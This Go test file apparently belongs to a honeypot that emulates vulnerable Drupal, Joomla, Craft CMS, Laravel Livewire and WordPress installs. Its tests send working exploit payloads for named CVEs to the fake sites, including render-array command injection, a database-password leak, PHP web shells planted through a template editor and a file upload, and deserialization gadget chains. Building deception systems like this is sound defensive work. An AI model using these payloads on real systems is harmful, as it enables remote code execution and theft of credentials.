package web

import (
	"encoding/base64"
	"fmt"
	"html"
	"net/url"
	"strings"
	"testing"

	"github.com/the-it-dept/honeypot/internal/svc"
)

// release is an install with a product at a version that begins so.
func release(t *testing.T, product, label, version string) *browser {
	t.Helper()
	for i := range 2000 {
		m := machine(fmt.Sprint("release ", i), false)
		if m.Story.HasOn(product, 80) && strings.HasPrefix(fmt.Sprint(newSite(svc.Deps{Machine: m}, false).k.app, "|", m.Pick(label, "7.54", "7.56", "7.57", "8.3.7", "8.4.5", "8.5.0"))[len(newSite(svc.Deps{Machine: m}, false).k.app)+1:], version) {
			return openAs(t, m, 80)
		}
	}
	t.Fatal("no install is like that")
	return nil
}

func TestDrupal(t *testing.T) {
	b := release(t, "drupal", "drupal/version", "7.")
	b.check(b.get("/"), 200, "X-Generator: Drupal 7 (http://drupal.org)", "Drupal 7 (http://drupal.org)")
	b.check(b.get("/CHANGELOG.txt"), 200, "Drupal 7.5")
	esc := url.QueryEscape
	for _, at := range []string{"/?q=user/password&", "/user/password?"} {
		r := b.check(b.do("POST", at+esc("name[#post_render][]")+"=passthru&"+esc("name[#type]")+"=markup&"+esc("name[#markup]")+"=id%3Bpwd", "form_id=user_pass&_triggering_element_name=name&_triggering_element_value=&opz=E-mail+new+Password"), 200)
		if !r.tagged("CVE-2018-7600") {
			t.Error("it has no number")
		}
		id := b.found(r, `<input type="hidden" name="form_build_id" value="([^"]+)" />`)
		b.check(b.do("POST", "/?q=file/ajax/name/"+esc("#value")+"/"+id, "form_build_id="+id), 200, www+"\n"+root, `[{"command":"settings"`)
		b.check(b.do("POST", "/?q=file/ajax/name/"+esc("#value")+"/"+id, "form_build_id="+id), 200, "unrecoverable") // it is gone
	}

	b = release(t, "drupal", "drupal/version", "8.")
	b.check(b.get("/core/CHANGELOG.txt"), 200, "Drupal 8.")
	const at = "/user/register?element_parents=account/mail/%23value&ajax_form=1&_wrapper_format=drupal_ajax"
	b.check(b.do("POST", at, "form_id=user_register_form&_drupal_ajax=1&"+esc("mail[#post_render][]")+"=passthru&"+esc("mail[#type]")+"=markup&"+esc("mail[#markup]")+"=id"), 200, www+"\n[{", "ajax-new-content")
	b.check(b.do("POST", "/user/register?element_parents=timezone/timezone/%23value&ajax_form=1&_wrapper_format=drupal_ajax", "form_id=user_register_form&_drupal_ajax=1&"+esc("timezone[a][#lazy_builder][]")+"=exec&"+esc("timezone[a][#lazy_builder][][]")+"=id"), 200, `"data":"`+www)
	b.check(b.do("POST", at, "form_id=user_register_form&_drupal_ajax=1&"+esc("mail[#post_render][]")+"=system&"+esc("mail[#markup]")+"="+esc("echo '<?php system($_GET[1]);' > sites/default/files/zq.php")), 200)
	b.check(b.get("/sites/default/files/zq.php?1=id"), 200, www)
	b.check(b.do("POST", "/user/login", "form_id=user_login&name=admin&pass=x"), 302, "SESS")
}

func TestJoomla(t *testing.T) {
	b := with(t, "joomla")
	s := newSite(b.d, false)
	r := b.check(b.get("/api/index.php/v1/config/application?public=true"), 200, "application/vnd.api+json", `"links":`, `"attributes":`, `"password":"`+s.k.DBPassword)
	if !r.tagged("CVE-2023-23752") {
		t.Error("it has no number")
	}
	b.check(b.get("/api/index.php/v1/config/application"), 401)
	b.check(b.get("/api/index.php/v1/users?public=true"), 200, `"username":"`+s.k.admin)
	b.check(b.get("/administrator/manifests/files/joomla.xml"), 200, "<version>4.")
	// The password of the database is the administrator's, and he has an editor.
	in := b.check(b.do("POST", "/administrator/index.php", "username="+s.k.admin+"&passwd="+url.QueryEscape(s.k.DBPassword)+"&option=com_login&task=login"), 302).cookie(b.d.Machine.Seed.Hex("joomla/cookie", 32))
	b.check(b.do("POST", "/administrator/index.php?option=com_templates&view=template&id=222&file="+base64.URLEncoding.EncodeToString([]byte("/error.php")), url.Values{"jform[source]": {"<?php system($_GET['c']);"}, "task": {"template.apply"}}.Encode(), in...), 200, "File saved.")
	b.check(b.get("/templates/cassiopeia/error.php?c=id"), 200, www)
	// What the editor takes from anybody.
	token := b.found(b.check(b.get("/"), 200, "Joomla"), `"csrf.token":"([a-f0-9]{32})"`)
	form, h := fileForm("profile_file", "zq.xml.php", "<?= 45*69 ?>", "task", "profiles.import", token, "1")
	b.check(b.do("POST", "/index.php?option=com_jce", form, h...), 200, `"success":true`)
	b.check(b.get("/tmp/zq.xml.php"), 200, "3105")
}

func TestCraft(t *testing.T) {
	b := with(t, "craft")
	js := func(token string) []string {
		return []string{"Content-Type", "application/json", "X-CSRF-Token", token}
	}
	const at = "/index.php?p=admin/actions/assets/generate-transform"
	token := b.found(b.check(b.get(at), 200), `"csrfTokenValue":"(.*?)"`)
	const probe = `{"assetId":1,"handle":{"width":123,"height":123,"as session":{"class":"craft\\behaviors\\FieldLayoutBehavior","__class":"GuzzleHttp\\Psr7\\FnStream","__construct()":[[]],"_fn_close":"phpinfo"}}}`
	b.check(b.do("POST", at, probe, js("wrong")...), 400)
	r := b.check(b.do("POST", at, probe, js(token)...), 200, "PHP Extension", "PHP Version", "CRAFT_")
	if !r.tagged("CVE-2025-32432") {
		t.Error("it has no number")
	}
	b.check(b.get("/index.php?p=admin/dashboard&a=<?=system('id')?>"), 200)
	b.check(b.do("POST", at, `{"assetId":1,"handle":{"width":123,"height":123,"as hack":{"class":"craft\\behaviors\\FieldLayoutBehavior","__class":"yii\\rbac\\PhpManager","__construct()":[{"itemFile":"/var/lib/php/sessions/sess_zq"}]}}}`, js(token)...), 200, www)
	b.check(b.do("POST", "/index.php", url.Values{"action": {"conditions/render"}, "configObject": {"x"}, "config": {`{"name":"a","as xyz":{"class":"\\GuzzleHttp\\Psr7\\FnStream","__construct()":[{"close":null}],"_fn_close":"phpinfo"}}`}}.Encode()), 200, "PHP Credits", "PHP Group", "CraftCMS")
}

func TestLivewire(t *testing.T) {
	var b *browser
	for i := 0; b == nil; i++ {
		if m := machine(fmt.Sprint("live ", i), false); m.Story.HasOn("laravel", 80) && newSite(svc.Deps{Machine: m}, false).livewire() {
			b = openAs(t, m, 80)
		}
	}
	r := b.check(b.get("/request-access"), 200)
	text := html.UnescapeString(r.body)
	token, snap := b.found(r, `data-csrf=["']([^"']+)`), b.found(&reply{Response: r.Response, body: text}, `(\{"data":.*?"checksum":"[0-9a-f]{64}"\})`)
	send := func(snap string, value any) *reply {
		return b.do("POST", "/livewire/update", toJSON(map[string]any{"_token": token, "components": []any{map[string]any{"snapshot": snap, "updates": map[string]any{liveField: value}, "calls": []any{}}}}), "Content-Type", "application/json")
	}
	b.check(send(snap, []any{}), 200, `"snapshot":`)
	b.check(send(strings.Replace(snap, "email", "e-mail", 1), "x"), 500, "CorruptComponentPayload")
	const gadget = `O:38:"Illuminate\Broadcasting\BroadcastEvent":2:{s:5:"dummy";O:40:"Illuminate\Broadcasting\PendingBroadcast":2:{s:9:"` + "\x00*\x00" + `events";O:31:"Illuminate\Validation\Validator":1:{s:10:"extensions";a:1:{s:0:"";s:6:"system";}}s:8:"` + "\x00*\x00" + `event";s:2:"id";}s:5:"queue";N;}`
	r = b.check(send(snap, []any{1, []any{map[string]any{"a": []any{map[string]any{"chained": []any{gadget}}, map[string]any{"s": "form", "class": `Illuminate\Broadcasting\BroadcastEvent`}}}, map[string]any{"s": "clctn", "class": `League\Flysystem\UrlGeneration\ShardedPrefixPublicUrlGenerator`}}}), 200, www)
	if !r.tagged("CVE-2025-54068") {
		t.Error("it has no number")
	}
	many := make([]any, 100)
	for i := range many {
		many[i] = gadget
	}
	parts := map[string]any{"snapshot": snap, "updates": map[string]any{"a": many, "b": many}}
	r = b.check(b.do("POST", "/livewire/update", toJSON(map[string]any{"_token": token, "components": []any{parts, parts, parts}}), "Content-Type", "application/json"), 200)
	if n := strings.Count(r.body, "uid=33"); n < 1 || n > 8 {
		t.Errorf("%d objects were built for one request", n)
	}
}

// Whether PHP gives itself away when its memory is full is told on some installs, and the question is recorded on all.
func TestPHP2Shell(t *testing.T) {
	body := "--\n" + strings.Repeat("x:\n", 200<<10) + strings.Repeat("--\nContent-Disposition:name=a[]"+strings.Repeat("[a]", 62)+";filename=\n\n", 1000)
	said := map[bool]bool{}
	for i := 0; len(said) < 2 && i < 200; i++ {
		m := machine(fmt.Sprint("full ", i), false)
		if !m.Story.HasOn("wordpress", 80) || said[m.Seed.Int("php/display", 2) > 0] {
			continue
		}
		b := openAs(t, m, 80)
		r := b.do("POST", "/", body, "Content-Type", "multipart/form-data; boundary=")
		if !r.tagged("CVE-2026-109618") {
			t.Error("not recorded")
		}
		said[strings.Contains(r.body, "Allowed memory size of 134217728 bytes exhausted")] = true
	}
	if len(said) != 2 {
		t.Errorf("answers %v", said)
	}
}
